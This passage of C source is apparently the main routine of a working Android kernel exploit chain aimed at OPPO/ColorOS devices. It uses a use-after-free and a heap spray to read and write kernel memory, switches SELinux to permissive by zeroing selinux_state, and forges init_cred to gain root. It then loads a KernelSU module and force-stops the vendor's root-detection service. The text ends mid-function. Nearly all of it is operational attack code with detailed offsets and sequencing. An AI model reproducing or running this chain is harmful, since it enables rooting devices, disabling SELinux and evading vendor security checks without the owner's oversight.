#define _GNU_SOURCE
#include "cmd_chain.h"
#include "anchor.h"
#include "chain.h"
#include "fake.h"
#include "ksu.h"
#include "pair.h"
#include "spray.h"
#include "uhid.h"
#include "util.h"

#include <signal.h>
#include <sys/prctl.h>
#include <sys/utsname.h>
#include <sys/syscall.h>
#include <sys/wait.h>

#define KOZ_CAP_VERSION_3 0x20080522U
#define KOZ_SHELL_DOMAIN "u:r:shell:s0"

static unsigned char koz_page[4096];

static unsigned long long koz_ld64(const unsigned char *p) {
    unsigned long long v;

    memcpy(&v, p, 8);
    return v;
}

static unsigned int koz_ld32(const unsigned char *p) {
    unsigned int v;

    memcpy(&v, p, 4);
    return v;
}

static int koz_is_kptr(unsigned long long p) {
    return (p >> 48) == 0xffff && p != ~0ULL;
}

/* capget() only reads cred->cap_effective, so it is safe to call while
 * task->real_cred is being rebuilt; getuid() derefs cred->user_ns
 * through whichever pointer is installed. */
struct koz_cap_hdr {
    uint32_t version;
    int pid;
};

struct koz_cap_data {
    uint32_t effective, permitted, inheritable;
};

static int koz_probe_caps(unsigned long long *eff) {
    struct koz_cap_hdr hdr;
    struct koz_cap_data data[2];

    hdr.version = KOZ_CAP_VERSION_3;
    hdr.pid = 0;
    memset(data, 0, sizeof(data));
    if (syscall(__NR_capget, &hdr, data) < 0)
        return -1;
    *eff = ((unsigned long long)data[1].effective << 32) | data[0].effective;
    return 0;
}

/* selinuxfs enforcing byte.  While permissive the write passes its own
 * AVC check and then stores exactly one byte, so the state ends clean. */
static int koz_enforce_set(int on) {
    int fd = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
    ssize_t n;

    if (fd < 0)
        return -1;
    n = write(fd, on ? "1" : "0", 1);
    close(fd);
    return n == 1 ? 0 : -1;
}

static int koz_enforce_get(void) {
    char b[8] = {0};
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
    ssize_t n;

    if (fd < 0)
        return -1;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    return b[0] == '1';
}

/* One run per boot: the UAF leaves the pad sibling dangling, so a second
 * fire on the same boot would walk a freed object. */
static int koz_boot_guard(void) {
    char bid[64] = {0}, prev[64] = {0};
    int bfd = open("/proc/sys/kernel/random/boot_id", O_RDONLY);
    char *nl;

    if (bfd >= 0) {
        ssize_t n = read(bfd, bid, sizeof(bid) - 1);

        close(bfd);
        if (n > 0)
            bid[n] = 0;
    }
    nl = strchr(bid, '\n');
    if (nl)
        *nl = 0;
    bfd = open("/data/local/tmp/cve99491/koa_boot", O_RDONLY);
    if (bfd >= 0) {
        ssize_t n = read(bfd, prev, sizeof(prev) - 1);

        close(bfd);
        if (n > 0)
            prev[n] = 0;
    }
    nl = strchr(prev, '\n');
    if (nl)
        *nl = 0;
    if (bid[0] && prev[0] && !strcmp(bid, prev))
        return 1;
    if (bid[0]) {
        int w = open("/data/local/tmp/cve99491/koa_boot",
                     O_WRONLY | O_CREAT | O_TRUNC, 0644);

        if (w >= 0) {
            (void)!write(w, bid, strlen(bid));
            (void)!write(w, "\n", 1);
            close(w);
        }
    }
    return 0;
}

/* Shell-phase preparation: everything that needs exec or the package
 * manager runs before the cred swap, while we are still in the shell
 * domain (AOSP policy forbids the kernel SID from exec'ing).
 *
 * `want` is the manager package the app selected.  It is used only as a
 * hint: every supported manager package is probed in turn, and the first
 * one that really owns a usable libksud wins, so an uninstalled choice
 * degrades to whatever manager is on the device instead of failing. */
static int koz_prep(const char *want, char *kmi, size_t kmi_cap,
                    char *kmi_gen, size_t gen_cap, char *pkg,
                    size_t pcap, char *ko_lib, size_t lib_cap, int *ko_fd) {
    if (koz_ksu_kmi(kmi, kmi_cap) < 0) {
        KOZ_LOG("[-] kmi derive failed");
        return -1;
    }
    if (koz_ksu_kmi_gen(kmi_gen, gen_cap) < 0)
        kmi_gen[0] = 0;
    if (koz_ksu_detect(want, pkg, pcap, ko_lib, lib_cap) < 0) {
        KOZ_LOG("[-] no manager with a usable libksud (want %s)",
                want && *want ? want : "?");
        return -1;
    }
    if (want && *want && strcmp(want, pkg))
        KOZ_LOG("[!] manager %s not usable; using %s", want, pkg);
    KOZ_LOG("[prep] kmi=%s gen=%s manager=%s ksud=%s", kmi,
            kmi_gen[0] ? kmi_gen : "-", pkg, ko_lib);
    {
        /* late-load carries the module inside libksud; the extracted file
         * is only needed by the raw finit_module fallback, so a manager
         * whose debug CLI names it differently must not abort the run. */
        char cmd[900];

        snprintf(cmd, sizeof(cmd),
                 "'%s' debug extract-binary %s_kernelsu.ko "
                 "/data/local/tmp/cve99491/koa.ko 2>/dev/null", ko_lib,
                 kmi_gen[0] ? kmi_gen : kmi);
        (void)!system(cmd);
    }
    *ko_fd = open("/data/local/tmp/cve99491/koa.ko", O_RDONLY | O_CLOEXEC);
    KOZ_LOG("[prep] ko fd=%d", *ko_fd);
    {
        /* kernel.modules_disabled==1 makes finit_module -EPERM no matter
         * what our creds are; report it before the swap. */
        int mf = open("/proc/sys/kernel/modules_disabled", O_RDONLY);
        char mb[8] = {0};

        if (mf >= 0) {
            ssize_t mn = read(mf, mb, sizeof(mb) - 1);

            close(mf);
            KOZ_LOG("[prep] modules_disabled=%c", mn > 0 ? mb[0] : '?');
        }
    }
    return 0;
}

/* Log the last `want` lines of a text file with a prefix.  Used for the
 * manager's own ksud output; only the tail is kept and each line is
 * clipped by the fixed buffer, which is all we need for diagnosis. */
static void koz_log_file_tail(const char *path, const char *prefix, int want) {
    char buf[4096];
    int fd = open(path, O_RDONLY);
    ssize_t n;
    char *p, *line;
    int seen = 0;

    if (fd < 0)
        return;
    n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return;
    buf[n] = 0;

    for (p = buf + n - 1; p >= buf; p--) {
        if (*p == '\n' && ++seen > want) {
            p++;
            break;
        }
    }
    if (p < buf)
        p = buf;

    for (line = p;;) {
        char *nl = strchr(line, '\n');
        size_t l;

        if (nl)
            *nl = 0;
        l = strlen(line);
        if (l > 0 && strcmp(line, "\r"))
            KOZ_LOG("%s%s", prefix, line);
        if (!nl)
            break;
        line = nl + 1;
        if (line >= buf + n)
            break;
    }
}

/* Fork one `<libksud> late-load …` attempt and wait for it.  A ksud that
 * rejects a flag can exit non-zero; one that hangs on a manager mismatch
 * is killed so the caller can try the next form.  The child's stdout and
 * stderr are captured and the tail is written to our log: the manager's
 * own error text ("unknown flag", "KMI mismatch", "verification failed")
 * is the only way to tell the forks apart when the load fails. */
static int koz_ksu_run(const char *lib, const char *kmi, const char *pkg,
                       int allow_shell, int wait_ms) {
    pid_t p = fork();
    int st = 0, waited = 0;
    static const char out_path[] = "/data/local/tmp/ksudlast.log";

    if (p < 0)
        return -1;
    if (p == 0) {
        char *av[10];
        int n = 0;
        int ofd;

        ofd = open(out_path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
        if (ofd >= 0) {
            (void)dup2(ofd, 1);
            (void)dup2(ofd, 2);
            if (ofd > 2)
                close(ofd);
        }
        av[n++] = (char *)lib;
        av[n++] = (char *)"late-load";
        if (kmi && kmi[0]) {
            av[n++] = (char *)"--kmi";
            av[n++] = (char *)kmi;
        }
        if (allow_shell)
            av[n++] = (char *)"--allow-shell";
        av[n++] = (char *)"--package-name";
        av[n++] = (char *)pkg;
        av[n] = NULL;
        execv(lib, av);
        _exit(127);
    }
    while (waited < wait_ms) {
        if (waitpid(p, &st, WNOHANG) == p) {
            KOZ_LOG("[%c] late-load%s%s status=%d",
                    allow_shell ? '+' : '-',
                    allow_shell ? " --allow-shell" : "",
                    (kmi && kmi[0]) ? "" : " (auto-kmi)",
                    WIFEXITED(st) ? WEXITSTATUS(st) : -1);
            koz_log_file_tail(out_path, "[ksu] ", 8);
            return WIFEXITED(st) ? WEXITSTATUS(st) : -1;
        }
        usleep(50000);
        waited += 50;
    }
    kill(p, SIGKILL);
    (void)waitpid(p, &st, 0);
    KOZ_LOG("[-] late-load hung (%d ms), killed", wait_ms);
    koz_log_file_tail(out_path, "[ksu] ", 8);
    return -1;
}

/* Scan a .ko image for its .modinfo "vermagic=" string.  Used only to
 * decide whether the raw finit_module fallback can possibly match this
 * kernel: a forced load of a mismatched module is the one way the loader
 * stage could destabilise the kernel later. */
static int koz_ko_vermagic(const char *path, char *out, size_t cap) {
    static const char key[] = "vermagic=";
    char buf[1 << 16];
    size_t keep = 0;
    int fd = open(path, O_RDONLY);

    if (fd < 0)
        return -1;
    for (;;) {
        ssize_t n = read(fd, buf + keep, sizeof(buf) - keep);
        size_t total;
        char *hit;

        if (n <= 0)
            break;
        total = keep + (size_t)n;
        hit = memmem(buf, total, key, sizeof(key) - 1);
        if (hit) {
            char *v = hit + sizeof(key) - 1;
            char *end = memchr(v, 0, (size_t)(buf + total - v));
            size_t len = end ? (size_t)(end - v) : (size_t)(buf + total - v);

            if (len >= cap)
                len = cap - 1;
            memcpy(out, v, len);
            out[len] = 0;
            close(fd);
            return 0;
        }
        keep = total < sizeof(key) - 1 ? total : sizeof(key) - 1;
        memmove(buf, buf + total - keep, keep);
    }
    close(fd);
    return -1;
}

/* Load the module through the manager's own ksud: with --allow-shell
 * first (that is what lets a uid-2000 shell use su afterwards), then
 * plain, and only then the raw syscall on the extracted image. */
/* Poll for the module after ksud exits.  The load is synchronous, so a
 * short wait is enough; the old 6 s loops only slowed the failure path. */
static int koz_poll_live(int iters, int ms) {
    for (int i = 0; i < iters; i++) {
        if (koz_ksu_module_live())
            return 1;
        usleep((useconds_t)ms * 1000);
    }
    return koz_ksu_module_live();
}

/* Load the module through the manager's own ksud: auto-detected KMI first
 * (newer managers only ship generation-qualified modules), then the bare
 * KMI, the explicit generation, and finally the plain form without
 * --allow-shell.  Only then the raw syscall on the extracted image. */
static int koz_load_module(const char *pkg, const char *ko_lib,
                           const char *kmi, const char *kmi_gen, int ko_fd) {
    int loaded = 0;

    (void)koz_ksu_run(ko_lib, NULL, pkg, 1, 45000);
    loaded = koz_poll_live(50, 25);
    KOZ_LOG("[%c] module live after late-load (auto-kmi)=%d",
            loaded ? '+' : '-', loaded);
    if (!loaded) {
        (void)koz_ksu_run(ko_lib, kmi, pkg, 1, 45000);
        loaded = koz_poll_live(50, 25);
        KOZ_LOG("[%c] module live after late-load=%d",
                loaded ? '+' : '-', loaded);
    }
    if (!loaded && kmi_gen && kmi_gen[0] && strcmp(kmi_gen, kmi)) {
        (void)koz_ksu_run(ko_lib, kmi_gen, pkg, 1, 45000);
        loaded = koz_poll_live(50, 25);
        KOZ_LOG("[%c] module live after late-load (gen=%s)=%d",
                loaded ? '+' : '-', kmi_gen, loaded);
    }
    if (!loaded) {
        (void)koz_ksu_run(ko_lib, kmi, pkg, 0, 45000);
        loaded = koz_poll_live(50, 25);
        KOZ_LOG("[%c] module live after plain late-load=%d",
                loaded ? '+' : '-', loaded);
    }
    if (!loaded)
        loaded = koz_poll_live(40, 25);   /* final grace before raw */

    if (!loaded && ko_fd >= 0) {
        /* CONFIG_MODULE_FORCE_LOAD is off, so MODULE_INIT_IGNORE_VERMAGIC
         * and IGNORE_MODVERSIONS are rejected outright and this is the
         * only raw attempt we ever make.  The kernel is the compatibility
         * judge: with MODVERSIONS, same_magic() compares only the flag
         * suffix of the vermagic and check_version() compares every
         * symbol CRC, so a mismatch is a clean -ENOEXEC with no partial
         * load.  Never bypass that check with force flags. */
        char vm[128] = {0};

        (void)koz_ko_vermagic("/data/local/tmp/cve99491/koa.ko", vm, sizeof(vm));
        KOZ_LOG("[prep] ko vermagic=%s", vm[0] ? vm : "?");
        {
            long frc = syscall(__NR_finit_module, ko_fd, "", 0);
            int ferr = errno;

            KOZ_LOG("[%c] finit_module rc=%ld errno=%d (fd=%d)",
                    frc == 0 ? '+' : '-', frc, ferr, ko_fd);
        }
        for (int i = 0; i < 40 && !loaded; i++) {
            loaded = koz_ksu_module_live();
            if (!loaded)
                usleep(50000);
        }
    }
    {
        int sf = access("/system/bin/su", X_OK);
        char mod[64] = {0};

        KOZ_LOG("[%c] /system/bin/su=%s", sf == 0 ? '+' : '-',
                sf == 0 ? "ok" : "missing");
        if (loaded && koz_ksu_module_live_named(mod, sizeof(mod)))
            KOZ_LOG("[+] module live: %s", mod);
    }
    if (loaded) {
        /* Manager-side view of the load (lkm / late_load / runtime_mode).
         * Some forks renamed the subcommand, and its absence is only a
         * log line, never a failure. */
        char cmd[900];
        FILE *f;

        snprintf(cmd, sizeof(cmd), "'%s' debug info 2>&1 | head -12", ko_lib);
        f = popen(cmd, "r");
        if (f) {
            char line[240];

            while (fgets(line, sizeof(line), f)) {
                char *nl = strchr(line, '\n');

                if (nl)
                    *nl = 0;
                if (line[0])
                    KOZ_LOG("[ksu] %s", line);
            }
            pclose(f);
        }
    }
    return loaded;
}

/* Dump the previous boot's console from pstore.  Only readable once this
 * process is uid 0 inside the permissive window, which is exactly when
 * this runs: the last panic is the most valuable diagnostic we have, and
 * nothing else in the chain can read it. */
static void koz_dump_pstore(void) {
    static const char *paths[] = {
        "/sys/fs/pstore/console-ramoops-0",
        "/sys/fs/pstore/console-ramoops",
        "/sys/fs/pstore/dmesg-ramoops-0",
    };
    static const char *marks[] = {
        "Kernel panic", "kernel BUG at", "Unable to handle", "BUG: ", "Oops"
    };
    size_t cap = 8u << 20, got = 0, hit = 0;
    int fd = -1;
    char *buf;

    for (unsigned i = 0; i < sizeof(paths) / sizeof(paths[0]) && fd < 0; i++)
        fd = open(paths[i], O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        KOZ_LOG("[!] pstore unavailable (errno=%d)", errno);
        return;
    }
    buf = malloc(cap);
    if (!buf) {
        close(fd);
        return;
    }
    for (;;) {
        ssize_t n = read(fd, buf + got, cap - 1 - got);

        if (n <= 0)
            break;
        got += (size_t)n;
        if (got >= cap - 1)
            break;
    }
    close(fd);
    if (got == 0) {
        free(buf);
        KOZ_LOG("[!] pstore empty");
        return;
    }
    buf[got] = 0;
    KOZ_LOG("[pstore] %zu bytes", got);
    for (unsigned m = 0; m < sizeof(marks) / sizeof(marks[0]); m++) {
        size_t ml = strlen(marks[m]), p = 0;

        while (p + ml <= got) {
            char *q = memmem(buf + p, got - p, marks[m], ml);

            if (!q)
                break;
            if ((size_t)(q - buf) > hit)
                hit = (size_t)(q - buf);
            p = (size_t)(q - buf) + ml;
        }
    }
    {
        size_t from = hit, to = hit, lines = 0;

        if (hit) {
            for (int i = 0; i < 70 && from > 0; i++) {
                from--;
                while (from > 0 && buf[from - 1] != '\n')
                    from--;
            }
        } else {
            from = got > 6000 ? got - 6000 : 0;
            while (from > 0 && buf[from - 1] != '\n')
                from--;
        }
        while (to < got && lines < 140) {
            to++;
            if (buf[to - 1] == '\n')
                lines++;
        }
        while (from < to) {
            char *nl = memchr(buf + from, '\n', to - from);
            size_t len = nl ? (size_t)(nl - (buf + from)) : to - from;

            if (len > 200)
                len = 200;
            KOZ_LOG("[pstore] %.*s", (int)len, buf + from);
            from += len;
            if (nl)
                from++;
        }
        if (!hit)
            KOZ_LOG("[!] no panic marker in pstore");
    }
    free(buf);
}

/* Full chain.  Order is load-bearing:
 *   1. prep, leak, and the uinput carrier are all created before the UAF,
 *   2. the bootstrap payload is armed before the touch sibling is freed,
 *   3. the free is followed by the spray with no syscall in between,
 *   4. once the carrier is armed every later write needs no reclaim. */
int koz_cmd_chain(const char *manager) {
    struct koz_anchor host;
    struct koz_chain chain;
    unsigned long long slide = 0, base = 0, task = 0, idle = 0;
    unsigned long long pco, rq, init_cred, selinux = 0, blob;
    char ko_lib[700], kmi[64], kmi_gen[64] = {0}, pkg[128] = {0};
    int ko_fd = -1, permissive = 0, pad = -1, rc;
    unsigned char idblob[KOZ_IDBLOB_SIZE];

    if (koz_boot_guard()) {
        KOZ_LOG("[-] chain already fired this boot; reboot first");
        return 7;
    }
    if (koz_pin(0) != 0 || koz_spray_setup() < 0) {
        KOZ_LOG("[-] cpu/spray setup failed");
        return 1;
    }
    if (koz_prep(manager, kmi, sizeof(kmi), kmi_gen, sizeof(kmi_gen), pkg,
                 sizeof(pkg), ko_lib, sizeof(ko_lib), &ko_fd) < 0)
        return 1;

    /* Let the prep stage's helper processes drain before the slab
     * sensitive part: a 2k allocation on this CPU inside the reclaim
     * window would take the freed touch slot. */
    KOZ_LOG("[step] settle");
    usleep(300000);

    if (koz_leak_slide(&slide) < 0) {
        KOZ_LOG("[-] slide leak failed");
        return 1;
    }
    KOZ_LOG("[+] slide=%#llx", slide);
    if (koz_leak_host(&host, &base) < 0) {
        KOZ_LOG("[-] host anchor calibration failed");
        return 1;
    }
    KOZ_LOG("[+] anchor base=%#llx", base);
    if (koz_chain_setup(&chain, &host, -1, base, slide) < 0) {
        KOZ_LOG("[-] chain setup failed");
        return 1;
    }
    if (chain.uin_fd >= 0)
        KOZ_LOG("[+] uinput trigger fd=%d axes=%u", chain.uin_fd, chain.nabs);
    else
        KOZ_LOG("[!] uinput trigger unavailable; pad chain only");

    {
        unsigned long long p0 = base + KOZ_UHID_OUTQ_OFF;

        KOZ_LOG("[step] arm target=%#llx", p0);
        if (koz_chain_arm(&chain, p0, EV_PWR,
                          (unsigned)((p0 >> 16) & 0xffff),
                          (int)(p0 >> 32)) < 0) {
            KOZ_LOG("[-] bootstrap arm failed");
            koz_anchor_close(&host);
            return 1;
        }
    }
    KOZ_LOG("[step] pair");
    if (koz_pair_uaf(&pad) < 0) {
        KOZ_LOG("[-] pair/uaf failed");
        koz_anchor_close(&host);
        return 1;
    }
    chain.pad_fd = pad;

    rc = koz_chain_selfcell(&chain, 1);
    KOZ_LOG("[%c] self cell rc=%d", rc == 0 ? '+' : '-', rc);
    if (rc != 0) {
        (void)koz_chain_quiesce(&chain);
        koz_park();
        return 2;
    }

    /* First read through the relocated outq: the waitq self pointer must
     * come back, which also confirms the uhid_device base. */
    rc = koz_chain_read_n(&chain, base + KOZ_UHID_WAITQ_SELF, koz_page, 8);
    if (rc < 0 || koz_ld64(koz_page) != base + KOZ_UHID_WAITQ_SELF) {
        KOZ_LOG("[-] waitq.self read %#llx (want %#llx)", koz_ld64(koz_page),
                base + KOZ_UHID_WAITQ_SELF);
        (void)koz_chain_quiesce(&chain);
        koz_park();
        return 4;
    }
    KOZ_LOG("[+] waitq.self ok");

    /* From here on the carrier carries every write and read; the pad
     * chain is only spent on the two grab halves that install it. */
    if (koz_chain_uinput_arm(&chain) < 0) {
        KOZ_LOG("[!] uinput trigger not armed; pad chain fallback");
    } else {
        KOZ_LOG("[+] uinput trigger armed (grab=%#llx)",
                base + KOZ_UHID_DATA_OFF + KOZ_COFF_H);
    }

    /* ---- __per_cpu_offset[] -> cpu0 runqueue -> our task ---- */
    if (koz_chain_read_n(&chain, KOZ_LINK_PERCPU_OFFSET + slide, koz_page,
                         64) < 0) {
        KOZ_LOG("[-] per_cpu_offset read failed");
        goto out_fail;
    }
    pco = koz_ld64(koz_page);
    if (!koz_is_kptr(pco)) {
        KOZ_LOG("[-] per_cpu_offset invalid %#llx", pco);
        goto out_fail;
    }
    rq = KOZ_LINK_RUNQUEUES + slide + pco;
    KOZ_LOG("[krn] rq=%#llx", rq);
    {
        int ok = 0;

        for (int t = 0; t < 3 && !ok; t++) {
            if (koz_chain_read_n(&chain, rq + KOZ_RQ_CURR, koz_page, 32) < 0)
                continue;
            task = koz_ld64(koz_page);
            idle = koz_ld64(koz_page + (KOZ_RQ_IDLE - KOZ_RQ_CURR));
            ok = koz_is_kptr(task) && task != idle;
        }
        if (!ok) {
            KOZ_LOG("[-] rq->curr read failed");
            goto out_fail;
        }
    }
    KOZ_LOG("[krn] task=%#llx idle=%#llx", task, idle);

    /* ---- forged cred template, taken from the static init_cred ---- */
    init_cred = KOZ_LINK_INIT_CRED + slide;
    if (koz_chain_read_n(&chain, init_cred, koz_page, KOZ_IDBLOB_SIZE) < 0) {
        KOZ_LOG("[-] init_cred read failed");
        goto out_fail;
    }
    if (koz_ld32(koz_page + KOZ_CRED_UID) != 0 ||
        koz_ld32(koz_page + KOZ_CRED_GID) != 0 ||
        !koz_is_kptr(koz_ld64(koz_page + KOZ_CRED_SECURITY))) {
        KOZ_LOG("[-] init_cred content unexpected");
        goto out_fail;
    }
    memcpy(idblob, koz_page, KOZ_IDBLOB_SIZE);
    {
        unsigned long long u = KOZ_IDBLOB_USAGE;

        memcpy(idblob + KOZ_CRED_USAGE, &u, 8);
    }
    memset(idblob + KOZ_CRED_RCU, 0, KOZ_CRED_RCU_SIZE);
    blob = base + KOZ_UHID_DATA_OFF + KOZ_COFF_IDBLOB;
    {
        const char *e = getenv("KOZ_SENTINEL_UID");

        if (e && *e) {
            unsigned u = (unsigned)strtoul(e, NULL, 0);

            for (int k = 0; k < 8; k++)
                memcpy(idblob + KOZ_CRED_UID + 4 * k, &u, 4);
            KOZ_LOG("[krn] sentinel uid=%u", u);
        }
    }
    /* arm() copies g_idblob verbatim, so this must come after the uid
     * patch above -- setting it earlier silently dropped the sentinel. */
    koz_fake_idblob_set(idblob);
    KOZ_LOG("[krn] blob=%#llx template=%#llx", blob, init_cred);

    /* ---- prove the task pointer is ours before touching its cred ---- */
    {
        const unsigned mark_code = 0x4200;   /* comm[1] stays NUL */
        const int mark_value = 0x5a4b;
        int marked = 0;

        for (int a = 0; a < 4 && !marked; a++) {
            char nm[17] = {0};

            if (koz_chain_write(&chain, task + KOZ_TASK_COMM, EV_PWR,
                                mark_code, mark_value) < 0)
                break;
            usleep(1000);
            if (prctl(PR_GET_NAME, nm, 0, 0, 0) != 0)
                continue;
            KOZ_LOG("[krn] comm probe %d: %02x %02x %02x %02x", a + 1,
                    (unsigned char)nm[0], (unsigned char)nm[1],
                    (unsigned char)nm[2], (unsigned char)nm[3]);
            /* get_task_comm() strscpy_pad()s, so the record's NUL at
             * comm[1] hides code/value: the EV_PWR type byte arriving in
             * comm[0] is the proof. */
            marked = (unsigned char)nm[0] == 0x16 && nm[1] == 0;
        }
        if (!marked) {
            KOZ_LOG("[-] task marker did not land; task unverified");
            goto out_fail;
        }
        KOZ_LOG("[+] task pointer verified through comm");
    }

    /* ---- SELinux permissive.  selinux_state = { bool enforcing; bool
     * initialized; bool policycap[8]; }.  Eight zero bytes clear all
     * three, so the policy counts as "not initialized" and
     * security_compute_av() allows everything without consulting or
     * auditing the policy.  That matters for the swap: with initialized=1
     * every syscall of this kernel-SID process is still audited while
     * permissive, and the verified port panicked its swap fire exactly
     * that way.  The initialized byte is restored right before setcon. */
    selinux = KOZ_LINK_SELINUX_STATE + slide;
    if (koz_chain_read_n(&chain, selinux, koz_page, 8) < 0) {
        KOZ_LOG("[-] selinux_state read failed");
        goto out_fail;
    }
    KOZ_LOG("[prep] selinux_state=%016llx", koz_ld64(koz_page));
    {
        int off = 0;

        for (int a = 0; a < 4 && !off; a++) {
            if (koz_chain_write(&chain, selinux, EV_SYN, 0, 0) < 0)
                goto out_fail;
            usleep(1000);
            if (koz_chain_read_n(&chain, selinux, koz_page, 8) == 0) {
                off = (koz_page[0] & 1) == 0 && (koz_page[1] & 1) == 0;
                KOZ_LOG("[%c] selinux_state=%016llx try=%d",
                        off ? '+' : '-', koz_ld64(koz_page), a + 1);
            }
        }
        if (!off) {
            KOZ_LOG("[-] permissive window not reached");
            goto out_fail;
        }
        permissive = 1;
    }

    /* ---- point task->cred at the forged cred, then rebuild real_cred in
     * the same window.
     *
     * The 8-byte record at cred-2 writes fake[0..5] over cred[0..5];
     * cred[6..7] keep the old pointer's 0xffff, so cred becomes the forged
     * pointer in one store.  That record's type word lands on
     * real_cred[6..7], so real_cred is WILD from this store until the
     * repair lands -- and that is not just our problem: OPPO's
     * oplus_bsp_midas module reads task->real_cred->uid from
     * midas_record_task_times() on context switches (verified in pstore:
     * "ldr x8, [x22, #0x900]; ldr w19, [x8, #8]" faulting on
     * 0x0016ff80...).  Every log, fsync, sleep or preemption inside that
     * window can take the machine down, so the swap, both repairs and the
     * equalize run back to back with no syscall in between; only the
     * verification afterwards may sleep.
     *
     * The repair is done twice on purpose: the EV_ABS 4-byte store has no
     * collateral damage but input_handle_abs_event() defuzzes it with the
     * dword at real_cred+18, while a defuzz-free EV_PWR store puts the
     * same 0xffff half back no matter what that dword holds.  The EV_PWR
     * store lands its type word on real_cred[4..5], and the equalize store
     * (cred-2 again) rewrites real_cred[0..5] and drops its own type word
     * on ptracer_cred[6..7], plus we NULL ptracer_cred right afterwards.
     * capget() reads __task_cred() = real_cred, so a missed equalize
     * leaves the old (still valid) pointer and is retried. ---- */
    {
        int rval = (int)((((unsigned long long)blob & 0xffff) << 16) | 0xffff);
        unsigned long long blob_lo32 = blob & 0xffffffffULL;
        int done = 0;

        for (int a = 0; a < 5 && !done; a++) {
            unsigned long long eff = 0;
            int fixed = 0;

            KOZ_LOG("[step] cred swap+repair %d", a + 1);
            if (koz_chain_write(&chain, task + KOZ_TASK_CRED - 2, EV_PWR,
                                (unsigned)(blob & 0xffff),
                                (int)((blob >> 16) & 0xffffffff)) < 0)
                goto out_fail;
            for (int r = 0; r < 3 && !fixed; r++)
                fixed = koz_chain_write_abs(&chain,
                                            task + KOZ_TASK_REAL_CRED + 6,
                                            rval) == 0;
            if (fixed) {
                fixed = 0;
                for (int r = 0; r < 3 && !fixed; r++)
                    fixed = koz_chain_write(&chain,
                                            task + KOZ_TASK_REAL_CRED + 4,
                                            EV_PWR, 0xffff, (int)blob_lo32) == 0;
            }
            if (fixed) {
                fixed = 0;
                for (int r = 0; r < 3 && !fixed; r++)
                    fixed = koz_chain_write(&chain,
                                            task + KOZ_TASK_REAL_CRED - 2,
                                            EV_PWR,
                                            (unsigned)(blob & 0xffff),
                                            (int)((blob >> 16) & 0xffffffff)) == 0;
            }
            if (!fixed) {
                KOZ_LOG("[!] repair chain write failed try=%d", a + 1);
                continue;
            }
            /* real_cred is valid again; only now may this task sleep or
             * log.  ptracer_cred still carries the equalize type word in
             * its top half (only read while traced), so NULL it. */
            (void)koz_chain_write(&chain, task + KOZ_TASK_PTRACER_CRED,
                                  EV_SYN, 0, 0);
            usleep(1000);
            KOZ_LOG("[step] cred uid=%d gid=%d", (int)getuid(), (int)getgid());
            if (getuid() != 0 || getgid() != 0) {
                KOZ_LOG("[-] id swap miss try=%d", a + 1);
                continue;
            }
            if (koz_probe_caps(&eff) == 0 && eff != 0)
                done = 1;
            KOZ_LOG("[%c] cap probe eff=%#llx", done ? '+' : '-', eff);
        }
        if (!done) {
            KOZ_LOG("[-] cred swap / real_cred equalize did not land");
            goto out_fail;
        }
        KOZ_LOG("[+] id swap + cred == real_cred");
    }

    /* The outq holds a raw kernel pointer while the chain is armed and
     * uhid_char_release() kfree()s every non-NULL slot on the last close:
     * disarm it before anything else, while the policy is still in its
     * not-initialized state (no AVC auditing).  After this only the
     * carrier remains, and only selinuxfs is read. */
    koz_dump_pstore();
    KOZ_LOG("[step] quiesce");
    (void)koz_chain_quiesce(&chain);

    /* ---- restore initialized=1: the swap ran with the policy "not
     * initialized" so nothing was audited, but security_context_to_sid()
     * needs the live policy to resolve u:r:shell:s0.  {enforcing=0,
     * initialized=1} is 0x00000100; the 4-byte EV_ABS store is defuzzed
     * with the dword at selinux+12, so preload a distant value first.  The
     * outq is already disarmed by then, so this cannot be read back --
     * setcon below verifies it instead (a dropped restore leaves the
     * process in the kernel SID, which attr/current shows). ---- */
    {
        int ok = 0;

        for (int a = 0; a < 3 && !ok; a++) {
            if (koz_chain_write_abs(&chain, selinux, (int)0x40000000) < 0 ||
                koz_chain_write_abs(&chain, selinux, 0x00000100) < 0)
                break;
            ok = 1;
        }
        KOZ_LOG("[%c] initialized restore attempted", ok ? '+' : '-');
    }

    /* ---- setcon to the profile's shell domain while permissive.  The
     * kernel takes the LSM_ATTR_CURRENT path of selinux_lsm_setattr:
     * prepare_creds() copies the forged cred into a fresh cred_jar object
     * with a regular lsm_cred_alloc() blob, sets its SID from the string
     * and commit_creds() installs it -- legal because cred == real_cred.
     * Without this the process would still be in the kernel SID when the
     * enforcing byte is restored, and every later syscall (the loader's
     * exec above all) would be denied. ---- */
    {
        int fd = open("/proc/self/attr/current", O_WRONLY | O_CLOEXEC);
        ssize_t wr = -1;

        if (fd >= 0) {
            wr = write(fd, KOZ_SHELL_DOMAIN, strlen(KOZ_SHELL_DOMAIN));
            close(fd);
        }
        KOZ_LOG("[%c] setcon rc=%zd errno=%d",
                wr == (ssize_t)strlen(KOZ_SHELL_DOMAIN) ? '+' : '-', wr, errno);
        if (wr != (ssize_t)strlen(KOZ_SHELL_DOMAIN)) {
            /* Degraded run: the module load happens while still permissive,
             * so don't throw the boot away.  After the enforce restore this
             * process only parks, and the loader child exits long before. */
            KOZ_LOG("[!] setcon rejected; continuing in the kernel SID");
        }
    }
    {
        char cur[64] = {0};
        int fd = open("/proc/self/attr/current", O_RDONLY | O_CLOEXEC);

        if (fd >= 0) {
            (void)!read(fd, cur, sizeof(cur) - 1);
            close(fd);
        }
        KOZ_LOG("[krn] attr/current=%s", cur);
        if (strstr(cur, KOZ_SHELL_DOMAIN) == NULL)
            KOZ_LOG("[!] not in the shell domain (degraded)");
    }

    {
        int live;

        KOZ_LOG("[step] loader");
        live = koz_load_module(pkg, ko_lib, kmi, kmi_gen, ko_fd);

        KOZ_LOG("[%c] module live=%d", live ? '+' : '-', live);
        if (live) {
            /* Vendor clean-up, mirroring the verified endgame: stop the
             * ColorOS root reporters before they can see uid 0, block the
             * system-side root-detection flag, and set the HAL types that
             * the KSU-injected policy breaks back to permissive.  All of
             * it is best effort and still inside the permissive window. */
            rc = system("am force-stop com.oplus.exsystemservice "
                        ">/dev/null 2>&1");
            KOZ_LOG("[%c] force-stop exsystemservice rc=%d",
                    rc == 0 ? '+' : '-', rc);
